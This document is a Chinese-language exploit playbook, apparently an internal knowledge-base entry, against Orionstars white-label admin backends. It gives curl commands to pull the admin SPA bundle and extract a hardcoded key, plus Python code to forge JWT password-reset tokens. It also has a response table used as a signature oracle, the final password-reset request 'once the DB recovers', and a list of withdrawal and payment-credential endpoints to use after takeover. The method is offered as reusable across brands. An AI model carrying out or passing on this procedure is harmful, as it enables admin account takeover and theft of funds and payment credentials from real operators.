# Orionstars 白标管理后台：SPA bundle 硬编码 JWT 密钥 → 伪造管理员密码重置令牌

## 0. 一句话结论

`admin.<brand>.com` 的管理端 SPA bundle 匿名可下，里面写死了一个常量字符串（下文记作 `JS_KEY`，前端用它做 localStorage JWT 的 AES 密钥）。后端**复用了同一个字符串**作为签发/校验 `PUT /api/v1/admin/verify-forget-password` 的 `newPasswordKey` 的 HS256 密钥。于是任何人都能离线造一个"合法"的密码重置令牌，唯一剩余阻断是后台业务库当时不可达。

> 诚实边界：本次验证到「验签通过 + 业务层按 claims 查库」为止，**没有真正改掉任何管理员口令**，因为 `127.0.0.1:5433` 处于 ECONNREFUSED。DB 恢复后按 §4 重跑即可完成接管。

## 1. 前置条件与定位密钥

- 目标 `admin.<brand>.com` 可直接访问（若域名被 CDN/代理接管，`--resolve` 钉源站 IP；执行机有系统代理必须 `--noproxy '*'`）。
- 无需账号、Cookie、Token。
- 前端 bundle 的 hash 每次发版都会变，必须现场取，不要复用旧文件名。

```bash
H=admin.<brand>.com
IP=<ORIGIN_IP>

# ① 首页引用的 JS
curl -sk --noproxy '*' --resolve $H:443:$IP https://$H/ \
  | grep -oE '/assets/[A-Za-z0-9_.-]+\.js' | sort -u

# ② 下载主 bundle 并 grep 硬编码常量
curl -sk --noproxy '*' --resolve $H:443:$IP \
  "https://$H/assets/index-<hash>.js" -o bundle.js

grep -oE '[A-Za-z_$]{1,4}="[A-Za-z0-9]{20,}"' bundle.js | sort -u | head -50
grep -oE 'AES\.encrypt\([^)]{0,40}\)' bundle.js | head
```

实测形态（密钥已脱敏，末尾 5 位保留用于比对）：

```js
const iKe="rb27cry2...8q8z90",
      Ken=n=>fte.AES.encrypt(n,iKe)
```

判据：同一个常量既出现在 `AES.encrypt(x, KEY)`（前端把 JWT 存 localStorage 前加密），又被 §3 证明是服务端 HS256 密钥。

## 2. 令牌构造

payload 字段名就是服务端 where 条件里的字段：`userId` + `username`。

```python
import base64, hmac, hashlib, json, time

JS_KEY = "<bundle 里 grep 到的完整字符串>"

def b64(b): return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def forge(payload, key=JS_KEY, alg="sha256"):
    h = b64(json.dumps({"alg": "HS256" if alg == "sha256" else "HS512", "typ": "JWT"},
                       separators=(",", ":")).encode())
    p = b64(json.dumps(payload, separators=(",", ":")).encode())
    sig = hmac.new(key.encode(), f"{h}.{p}".encode(), getattr(hashlib, alg)).digest()
    return f"{h}.{p}.{b64(sig)}"

now = int(time.time())
tok = forge({"userId": 1, "username": "admin", "iat": now, "exp": now + 3600})
print(tok)
```

## 3. 验签 oracle（三态对照，缺一则不能定性）

```bash
curl -sk --noproxy '*' --resolve $H:443:$IP \
  -X PUT "https://$H/api/v1/admin/verify-forget-password" \
  -H 'Content-Type: application/json' \
  -d "{\"newPasswordKey\":\"$TOKEN\",\"password\":\"\"}"
```

| 组 | 令牌 | 实测响应 | 判读 |
|---|---|---|---|
| 阴性对照 | `HS256("supersecret", {userId,username})` | 500 `{"success":false,"message":"An unexpected error occurred","errors":[{"code":500}]}` | 验签失败被统一掩码 |
| 阴性对照（near-miss） | 同一 `JS_KEY` 但末尾字符改一位（…8**z91**） | 同上掩码错误 | 差异只在签名 → oracle 成立 |
| 阴性对照（exp） | `JS_KEY` + 已过期 `exp` | 同上掩码错误 | exp 生效 |
| **阳性** | `HS256(JS_KEY, {userId:1, username:"admin"})` | 500 `{"message":"connect ECONNREFUSED 127.0.0.1:5433","errors":[{"code":1004}]}` | 验签通过，已进入 Sequelize 业务分支 |
| 阳性（字段探针） | `HS256(JS_KEY, {userId:1})` 缺 username | 500 `WHERE parameter "admin_username" has invalid "undefined" value` | 服务端确已解出 claims 并拼 where 条件 |
| alg 探针 | `HS512(JS_KEY, 同 claims)` | 同样 `ECONNREFUSED` | **alg 未固定**，只校验签名 |

其中最后两条把「伪造」从"500 长得不一样"升级为"服务端真的在用我们的 claims 查库"。

## 4. DB 恢复后的完成路径

```bash
# 真正的改密请求：把 password 换成目标口令
curl -sk --noproxy '*' --resolve $H:443:$IP \
  -X PUT "https://$H/api/v1/admin/verify-forget-password" \
  -H 'Content-Type: application/json' \
  -d "{\"newPasswordKey\":\"$TOKEN\",\"password\":\"<NEW_PWD>\"}"
```

成功判据：HTTP 2xx + 信封 `success:true`（或不再出现 1004/掩码错误）；随后用该邮箱/账号 + 新口令调 `POST /api/v1/admin/login`（注意：该后台 login 的 password 走 base64，不是明文）能拿到会话即完成接管。

> login 走 base64 这一条来自同目标的 DB 报错回显条目（kb id 1284），不是本轮重新验证的结论。

## 5. 拿到后台之后（出金面的落点）

- `/api/v1/reports/*`、`/api/v1/wallet/all-withdraw-request`、`/api/v1/settings/user-daily-withdrawal-limit`：读对账、提现队列与单日限额配置。
- `provider` / 通道配置接口：读支付/代付通道商户号与签名材料（同目标玩家端 bundle 里也泄露过 XXPay/DollarPay 凭据，见 kb 1279）。
- 真正"到账"仍以通道回调/订单终态为准，后台点审批返回 200 不算到账。

## 6. 常见失败原因

- **走了代理/CDN**：返回 403/520 HTML，或空 body，看起来像"被拦"。必须 `--noproxy '*'` + `--resolve` 直连源站。
- **bundle 文件名用了旧的**：hash 变更后 404，误判成"密钥没了"。必须从首页现取。
- **exp 过期或 claims 字段名写错**（如写成 `id`/`user_id`）：会掉回统一掩码错误，看起来像"密钥不对"。
- **忘了对照组**：只看到 500 就下结论是误判——本环境阴性/阳性都是 500，只有 message/errors.code 不同。
- **把 `ECONNREFUSED` 当失败**：恰恰相反，它是本轮最强的阳性信号（验签通过后才可能触到 DB）；真正的失败是 `An unexpected error occurred`。
- **误把本条当"已接管"**：DB 不可达时口令一个都没改，必须按 §4 复核。

## 7. 跨目标适用性

这是 Orionstars 系白标后台的通用模式（同一套前端模板 + 前端常量复用为后端密钥）。换目标时：
1. 先按 §1 在 `admin.<brand>.com/assets/*.js` 里找同类 `AES.encrypt(x, KEY)` 常量；
2. 直接打 `PUT /api/v1/admin/verify-forget-password`，用 §3 的差异化响应做 oracle；
3. 若该环境已改为环境变量注入密钥，oracle 会始终返回统一掩码错误 —— 记 negative，不要硬说通。
